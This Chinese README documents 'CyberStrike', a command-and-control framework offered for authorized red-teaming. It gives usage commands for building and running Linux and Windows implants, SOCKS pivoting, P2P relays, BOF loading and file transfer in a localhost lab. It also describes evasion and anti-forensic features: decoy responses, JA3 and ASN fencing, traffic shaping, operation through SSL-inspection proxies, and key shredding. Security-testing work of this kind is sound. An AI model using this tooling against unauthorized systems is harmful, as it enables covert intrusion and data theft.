# CyberStrike

CyberStrike 是 `Docs/` 中设计的下一代人机协同 C2 的实现工程。核心约束是
**AI 可拔插、零 AI 也能完整手工运行**：Teamserver、植入体、CLI/Web 构成可独立
工作的确定性子系统，AI 编排运行时、构建工厂、离线解析器都是可选的外部进程。

> 仅用于有明确授权的红队演练与渗透测试。设计依据见 `Docs/`，实施路线见
> `Docs/C2实现方案.md`。

## 当前状态

- **M0（完成）**：契约与工程骨架。
  - 五份 Protobuf 契约：上线协议、世界模型、任务/租约、能力契约、插件 ABI。
  - `buf lint`、Go + TypeScript 代码生成、初始 SQLite 迁移与幂等测试、CI。
  - `internal/wire` 确定性帧编解码与 golden/fuzz 测试。
  - 能力清单 JSON Schema、插件 ABI 说明、ADR 0001。
- **M1（完成）**：零 AI 人工闭环步行骨架。
  - Teamserver：单写协程 SQLite、Outbox 分发器 + 事件总线、内存只读图投影；
    世界模型 v1（Host/Endpoint/Session/Identity + CONTROLS/EXPOSES）；
    任务状态机 v1（幂等键、租约初版、最小 RoE 范围检查、Blob 卸载）；
    HTTP/1.1 + `Noise_IK` 网关（每植入体密钥、显式 nonce 重放窗口）。
  - `c2ctl`：login、listener、implant enroll、sessions、run、task、
    capabilities、events、trace、artifact。
  - Workhorse Linux 植入体：`whoami` / `hostname` / `ps` / `ls` / `cat`，
    原生系统调用、结构化 Protobuf 回执、ExecutedTaskRing 雏形。
  - `tests/e2e` 真实拉起三个二进制验证上线、任务、Trace、事件与杀进程重启恢复。
- **M2（核心 P0 闭环完成；原生 C/ASM Ghost 与部分扩展待补）**：
  - L3 Pivot 多路复用 + `c2ctl socks` 本地 SOCKS5（gRPC Tunnel → PIVOT 帧 →
    植入体原生 connect），支持半关闭与有界队列，活跃代理时轮询升档到 50ms。
  - `c2ctl build`：单次载荷密钥、Kill-Date、`-ldflags` 内嵌配置编译 Workhorse，
    并登记 payload 血缘；`payloads` 查看。
  - `linux.upload` / `linux.rm`、footprint 台账、`cleanup plan/run` 自动核销；
    `implant revoke` 吊销密钥并立即丢弃现存 transport；`sessions close`。
  - `c2ctl download` / `c2ctl upload`：按 64KiB 分片、`.part` + 状态文件断点续传、
    可选速率限制；下载大分片经 Blob 卸载后用 `artifact get` 取回。
  - 分片上传：`linux.upload_chunk`（按 offset 写、truncate、AT_LEAST_ONCE 可重试）
    与 footprint 去重，一个目标路径只产生一条待清理足迹。
  - P2P 中继：`linux.p2p_listen` 父节点监听 TCP 并原样转发到 Teamserver；
    `c2ctl build --server-url` 构建指向父节点的子载荷，子节点经父节点完成
    Noise_IK 上线、轮询与任务执行。
  - `linux.bof`：x86-64 COFF 解析、节加载、重定位、可执行内存与 MS x64 ABI
    调用（linux/amd64）。
  - Windows 平台与 Ghost 档：Windows 主机信息、`whoami`/`ls`/`ps`/`cat`/
    upload/rm；`c2ctl build --goos windows --goarch amd64 --ghost` 构建
    `-tags ghost` 的裁剪档，不编译 Pivot/P2P 引擎（当前与 Workhorse 共享 Go
    内核；原生 C/ASM Stage-0 与对抗层尚未实现）。
  - Windows COFF/BOF：VirtualAlloc 分节加载、重定位、`__imp_` 导入槽与
    `DLL$Func` 动态解析（`KERNEL32$...` 等）；Beacon API 兼容子集
    （DataParse/DataInt/DataShort/DataLength/DataExtract/DataPtr、
    FormatAlloc/Reset/Free/Append/Printf/ToString/Int、
    BeaconPrintf/BeaconOutput/IsAdmin、token 桩与 toWideChar）；`BofResult`
    回传输出；`c2ctl bof` 支持 `--arg s:/z:/b:/i:/S:` 参数打包。
  - e2e 覆盖以上全流程，不启动 `agentd`、不配置 LLM；Windows 分支在本地
    rootless Wine 下验证（无 Wine 时自动跳过）。
- **M2 剩余项**：原生 C/ASM Windows Ghost Stage-0 与对抗/睡眠混淆层；更完整的
  Beacon API/WinAPI BOF 兼容面；基于 L3 RELAY 的隔离 P2P / SMB Named Pipe；
  完整信用窗口流控；OOB 旁路与位图 SACK。
- **M3（核心边缘前置闭环完成；管理面 mTLS 强制与部分基建编排待补）**：
  - 边缘网关 `edge/gateway`（无状态、仅 stderr 日志、内存中保存 Profile 与
    短期缓存）：TLS 上终结 HTTP/1.1、HTTP/2 与 WebSocket；L1 准入含 Host 精确
    绑定、Method/Path 路由、JA3 允许/拒绝列表、静态 ASN/CIDR 围栏、按请求
    nonce 的时间窗 HMAC 边缘令牌、旋转布隆过滤器防重放。
  - 统一失败预言机：任何准入/解码/回源失败都走同一诱饵路径（可配置
    `--decoy-url` 反代，否则内置高仿真业务页），不返回差异化错误。
  - 回源隧道：边缘主动发起 `EdgeBackhaulService.Connect` 双向 mTLS 流；服务端
    证书由控制面 CA 签发，边缘客户端证书由独立边缘 CA 签发；服务端校验
    role=edge、serial 与节点 ACTIVE 状态，只接受 `/v1/handshake`、`/v1/poll`
    原始 L2 密文转发与遥测，不接受任何控制面管理 RPC。撤销边缘节点会即时
    下发 `EdgeRevoked` 并断开回源流。
  - 结构化 L1 塑形：JSON Profile 描述字段位置（payload/timestamp/chaff）、
    `base64url_nopad` 编解码、Header/Query 令牌位置与 chaff 长度/字母表；
    多版本同路径共存、Profile 发布后经回源流热推送，无需重启边缘或控制面；
    `profiles/example-saas-telemetry.json` 为示例。
  - 边缘生命周期与迁移：`c2ctl edge create/list/revoke`、`profile publish/list`、
    `listener endpoints`（`UpdateEndpoints` 控制帧推送给存量会话）；
    植入体支持按优先级排序的主/备端点自动切换，并在 `UpdateEndpoints` 后
    计划迁移；保持同一 Noise_IK transport 与 session ID。
  - 静态信封加密：`--passphrase-file` 触发 Argon2id 派生 KEK（`mlock` +
    `MADV_DONTDUMP`），解密 `key_envelope.sealed` 中的 db/blob/vault 三个 32
    字节 DEK；数据库通过 `modernc.org/sqlite/vfs/xts` 使用 AES-256-XTS 页级
    加密（rollback journal + `synchronous=FULL`，加密模式不支持 WAL），Blob
    使用 HKDF-SHA256 派生的逐文件密钥 + XChaCha20-Poly1305，服务端 Noise 静
    态密钥与 CA 私钥用 vault DEK 密封。`c2ctl key shred --confirm` 覆写并删除
    密钥头后 DB/Blob 不可解密；`--deadman-timeout` 默认执行可逆冷锁（关闭服务、
    驱逐内存密钥、保留密钥头，重启输入口令即可恢复），不自动焚毁。
  - 分域 PKI：控制面 CA 与边缘 CA 物理隔离；`c2ctl pki issue-role` 签发
    operator/ai/builder/analyzer 短效证书，`pki revoke/list` 维护吊销台账；
    离线 Ed25519 冷端签名密钥由 `c2ctl pki cold-root` 本地生成、不上传服务端。
  - 控制面 mTLS：独立 `--admin-mtls-addr`（默认 `127.0.0.1:7445`）终结
    `ControlService`；服务端证书由控制面 CA 签发，客户端必须持已登记、
    未吊销的短效角色证书。每 RPC 复核证书角色/序列号/过期与吊销状态，
    按最小权限矩阵授权（operator 全量；ai 只读+任务编排，禁止管理与 Tunnel；
    builder 仅 `GetServerInfo/RecordPayload/Keepalive`；analyzer 仅
    `GetServerInfo/GetArtifact/Keepalive`）。吊销后下一次 RPC 立即
    `PermissionDenied`，活动 `WatchEvents` 等服务端流被同步取消。
    `c2ctl login --cert/--key/--ca` 支持证书登录，旧 token 管理端口保留作
    首次签发角色证书的 bootstrap 通道。
  - 验证：`internal/edge` 单测覆盖 HTTP/1.1、HTTP/2、WebSocket、诱饵、重放、
    JA3/CIDR 拦截；`tests/e2e` 的 `TestM3EdgeEnvelopeLifecycle` 覆盖真实二进制
    的加密启动、多层边缘、v1/v2 热更新、主边缘失联切换、UpdateEndpoints 迁移、
    边缘吊销与恢复、DB/Blob 密文检查与密钥头焚毁；`TestM3DeadManFreezeAndUnlock`
    覆盖死手开关冷锁与口令恢复；`TestM3ControlMTLS` 覆盖证书登录、角色权限
    拒绝、builder/analyzer 受限 RPC、既有连接吊销与活动流取消。
- **M3 后续项**：关闭 legacy token 管理端口/按具体 Agent 细分角色证书并与
  MCP 衔接；真实 GeoIP/ASN 情报源；ACME 证书与云 API IaC 编排/域名资产池；
  塑形低频词典编码与金丝雀字节码；DoH/Dead-Drop 备用载体；进程内无重启解锁
  （当前冷锁后需重启进程并重新输入口令）；一次性载荷托管。

## 目录

```
proto/cyberstrike/v1/   五份契约与共享消息
gen/go/                 生成的 Go 代码
schema/                 capability manifest JSON Schema
internal/store/         嵌入式 SQLite 迁移、单写协程、Outbox、审计
internal/wire/          L3 帧确定性编解码与校验
internal/worldmodel/    世界模型 v1：观测、归并、规范节点/边、图投影
internal/task/          任务状态机 v1、派发、结果归一化、footprint 生命周期
internal/gateway/       植入体 HTTP/Noise_IK 网关
internal/pivot/         服务端 L3 Pivot/SOCKS 隧道流管理
internal/coffload/      x86-64 COFF 加载器与 MS x64 ABI 调用（Linux/Windows）
internal/beacon/        Windows Beacon API 兼容子集（BOF 回调）
internal/envelope/      Argon2id 密钥信封、DEK 管理与数据密封
internal/memlock/       mlock 锁页内存（KEK/DEK，免 GC/免 swap/core）
internal/pki/           控制面/边缘分域 CA、角色证书、冷端 Ed25519 签名
internal/shaping/       结构化 L1 流量 Profile、时间窗 HMAC 令牌与编解码
internal/edge/          边缘准入、JA3、防重放、诱饵、回源流与 WebSocket
internal/server/        Teamserver 启动、gRPC 控制面、鉴权与令牌
internal/noisechan/     Noise_IK 配置与显式 nonce 封装
internal/blob/          内容寻址 Blob 存储
internal/capability/    M1 内置能力注册表
internal/provision/     植入体配置格式（c2ctl 写、植入体读）
cmd/{teamserver,c2ctl,agentd}  Teamserver / CLI / 可选 AI 运行时入口
implant/workhorse/      Linux Workhorse 与 Windows/Ghost Go 构建档
implant/abi/            插件 ABI 契约说明
edge/gateway/           无状态边缘前置二进制（L1 准入/诱饵/mTLS 回源）
profiles/               结构化 L1 塑形 Profile 示例
scripts/wine-local.sh   本地用户态 Wine 启动器（Wine 不随仓库分发）
tests/e2e/              端到端测试（Linux 生命周期 + Windows Ghost/BOF）
web/                    TypeScript 契约生成物与前端工程
edge/ builder/ analyzer/ agent/   后续里程碑
Docs/                   设计文档与实施计划
adr/                    架构决策记录
```

## 开发命令

依赖：Go 1.26+、buf 1.76+、Node 24+。

```bash
make proto       # buf generate（Go + TS）
make lint        # buf lint
make test        # go test ./...
make build       # go build ./...
make typecheck   # web 下 tsc --noEmit
make check       # lint + test + build + typecheck
make e2e         # 真实二进制端到端测试（Linux 生命周期 + Windows/Wine）
```

首次使用前安装生成器：

```bash
go install github.com/bufbuild/buf/cmd/buf@v1.76.0
go install google.golang.org/protobuf/cmd/protoc-gen-go@v1.36.12
```

`make breaking` 针对 Git 基线分支（默认 `main`）检查 Proto 兼容性。

## M1 手动验收

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/workhorse ./implant/workhorse

./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# scope 必须覆盖 CheckinReport 里的全部 IPv4 地址（多网卡主机重复传 --scope）
./bin/c2ctl listener create --name lab --url http://127.0.0.1:8080 \
  --vrf vrf-lab --scope 127.0.0.0/8
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json
./bin/workhorse -config implant.json &

./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait
./bin/c2ctl run <session_id> linux.cat --param path=/etc/hostname --wait
./bin/c2ctl trace <trace_id>
./bin/c2ctl events --follow
```

自动化版本见 `tests/e2e`；端到端测试在临时目录中启动 Teamserver、植入体和
`c2ctl`，不需要预先占用端口或写入 `~/.config`。

## M2 快速验证

```bash
# 在 M1 手动步骤的 listener/session 就绪后：
./bin/c2ctl build --listener <listener_id> --out payload.bin --source .
./payload.bin &                       # 内嵌配置，无需 -config

./bin/c2ctl socks --session <session_id> --listen 127.0.0.1:1080

./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo.txt --param data_base64=aGVsbG8= --wait
./bin/c2ctl cleanup plan
./bin/c2ctl cleanup run --session <session_id>

./bin/c2ctl download <session_id> /path/to/large-file --out local.bin --chunk-size 65536
./bin/c2ctl upload <session_id> ./local.bin /tmp/remote.bin --chunk-size 65536
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param listen=127.0.0.1:18080 --param target=127.0.0.1:8080 --wait
./bin/c2ctl build --listener <listener_id> --out child.bin --source . \
  --server-url http://127.0.0.1:18080
./bin/c2ctl run <session_id> linux.bof \
  --param path=internal/coffload/testdata/bof_demo.o --wait
./bin/c2ctl bof <session_id> tests/e2e/testdata/bof_beacon_demo.o \
  --arg z:world --arg i:42          # Windows 会话：Beacon API + KERNEL32$ 导入
./bin/c2ctl implant revoke <implant_uuid>
```

`python3` 或自带的 SOCKS5 客户端可通过 `socks` 监听访问目标可达网络。
端到端自动化见 `tests/e2e`（`make e2e`）。

## M3 边缘前置与信封加密快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/edge ./edge/gateway

# 1. 口令文件启用信封加密（Argon2id → KEK → db/blob/vault DEK）
head -c 32 /dev/urandom | base64 > ./passphrase && chmod 600 ./passphrase
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --passphrase-file ./passphrase --edge-addr 127.0.0.1:7444 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 2. 建 Listener（自动生成 per-listener L1 边缘密钥）并发布塑形 Profile
./bin/c2ctl listener create --name edge-lab --url http://127.0.0.1:8080 \
  --vrf vrf-edge --scope 127.0.0.0/8
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 1 --file profiles/example-saas-telemetry.json

# 3. 注册并启动两个边缘节点（mTLS 回源自动建立并拉取 Profile）
./bin/c2ctl edge create --name edge-a --listen 127.0.0.1:9443 --out edge-a.json
./bin/edge --config edge-a.json &
./bin/c2ctl edge create --name edge-b --listen 127.0.0.1:9444 --out edge-b.json
./bin/edge --config edge-b.json &

# 4. 构建经主/备边缘上线的载荷（L1 只看到 L2 密文）
./bin/c2ctl build --listener <listener_id> --out edge-payload --source . \
  --edge-url https://127.0.0.1:9443 --edge-url https://127.0.0.1:9444
./edge-payload &
./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait

# 5. 热发布 v2（v1 保持共存）、计划迁移、吊销、PKI 与密钥焚毁
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 2 --file profiles/example-saas-telemetry.json
./bin/c2ctl listener endpoints <listener_id> \
  --url https://127.0.0.1:9444 --url https://127.0.0.1:9443
./bin/c2ctl edge list
./bin/c2ctl edge revoke <edge_id>
./bin/c2ctl pki issue-role --role ai --name recon --out-prefix ./ai-recon
./bin/c2ctl key shred --confirm      # 不可逆：删除密钥头并停止 teamserver
```

### 控制面 mTLS 登录

先用保留的 token 管理端口签发短效操作员证书，再用独立的凭据文件走 mTLS：

```bash
./bin/c2ctl pki issue-role --role operator --name alice --out-prefix ./alice
export CYBERSTRIKE_CREDENTIALS=./creds-alice.json
./bin/c2ctl login --server 127.0.0.1:7445 \
  --cert ./alice.crt --key ./alice.key --ca ./alice-ca.crt --name alice
./bin/c2ctl listener list
./bin/c2ctl pki issue-role --role builder --name factory --out-prefix ./factory
./bin/c2ctl pki revoke <serial>      # 下一次 RPC 立即 PermissionDenied，活动流同步取消
unset CYBERSTRIKE_CREDENTIALS
```

角色权限：`operator` 可调用全部 `ControlService`；`ai` 可读会话/事件/能力并
`CreateTask`，但不能创建 Listener/修改边缘或 Profile/吊销或焚毁；`builder`
仅允许 `GetServerInfo`/`RecordPayload`/`Keepalive`；`analyzer` 仅允许
`GetServerInfo`/`GetArtifact`/`Keepalive`。`--admin-mtls-addr -` 可关闭 mTLS
监听，`--admin-mtls-host <dns>`（可重复）追加服务端证书 SAN。

边缘 `ListenAddr` 是纯 `host:port`，载荷的 `--edge-url` 使用 `https://`（边缘
节点默认生成内存内一次性自签外层证书；植入体不固定外层证书，真实认证由
L2 Noise_IK 完成，以兼容企业 SSL 审查代理）。WebSocket 载体使用同一结构化
Profile，令牌放在 Query 中（`gate.token_in=query`），边默认监听 HTTP/1.1 与
HTTP/2（ALPN `h2`）。`--deadman-timeout 30m` 启用可逆冷锁；`key shred` 需要
显式 `--confirm`。

端到端自动化见 `tests/e2e`（`make e2e` / `go test ./tests/e2e -run M3 -v`）。

## 本地 Wine 运行环境

当前机器没有 root 免密权限，Wine 以用户态方式从 Kali 源提取安装：

```bash
# 已存在的本地目录（不随仓库分发）
#   ~/.local/share/cyberstrike/wine-root    # libwine/wine64/wine-common 等
#   ~/.local/share/cyberstrike/wineprefix2  # WINEPREFIX
./scripts/wine-local.sh /tmp/winhello.exe   # 运行 mingw 编译的 Windows PE
```

脚本默认使用上述路径，可用 `CYBERSTRIKE_WINE_ROOT` 覆盖。仓库里没有 Windows 二进制；
需要时用 `x86_64-w64-mingw32-gcc` 现场编译即可：

```bash
# 构建 Windows Ghost 档载荷并登记血缘
./bin/c2ctl build --listener <listener_id> --out ghost.exe --source . \
  --goos windows --goarch amd64 --ghost
./scripts/wine-local.sh ./ghost.exe &

# 重新编译 Beacon API 测试 BOF（如修改了夹具）
x86_64-w64-mingw32-gcc -c -O2 -fno-stack-protector \
  -fno-asynchronous-unwind-tables -fno-ident -mno-stack-arg-probe \
  -o tests/e2e/testdata/bof_beacon_demo.o \
  tests/e2e/testdata/bof_beacon_demo.c

# Windows Wine 端到端（未安装本地 Wine 时测试自动 skip）
go test ./tests/e2e -run TestWindowsGhostBOF -v
```

`linux/amd64` 的 `linux.bof` 不依赖 Wine。
